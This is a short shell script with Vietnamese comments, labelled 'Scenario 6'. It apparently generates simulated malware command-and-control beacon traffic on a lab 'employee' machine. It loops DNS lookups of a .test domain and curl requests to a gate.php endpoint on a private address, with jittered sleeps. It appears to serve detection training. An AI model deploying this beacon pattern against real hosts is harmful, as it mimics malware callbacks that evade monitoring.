#!/bin/sh
# KỊCH BẢN 6 — Mã độc gọi về máy chủ C2 định kỳ (beacon) (chạy trên mophong-nhanvien)
N=${1:-20}
for i in $(seq 1 $N); do
  dig +short @10.66.0.20 update.badcorp.test >/dev/null 2>&1
  curl -s -o /dev/null -A "BeaconBot/1.0 (beacon)" "http://10.66.0.201/gate.php?id=KT-PC07&seq=$i"
  sleep $(shuf -i 9-11 -n 1)
done
echo "[+] Đã gửi $N beacon"
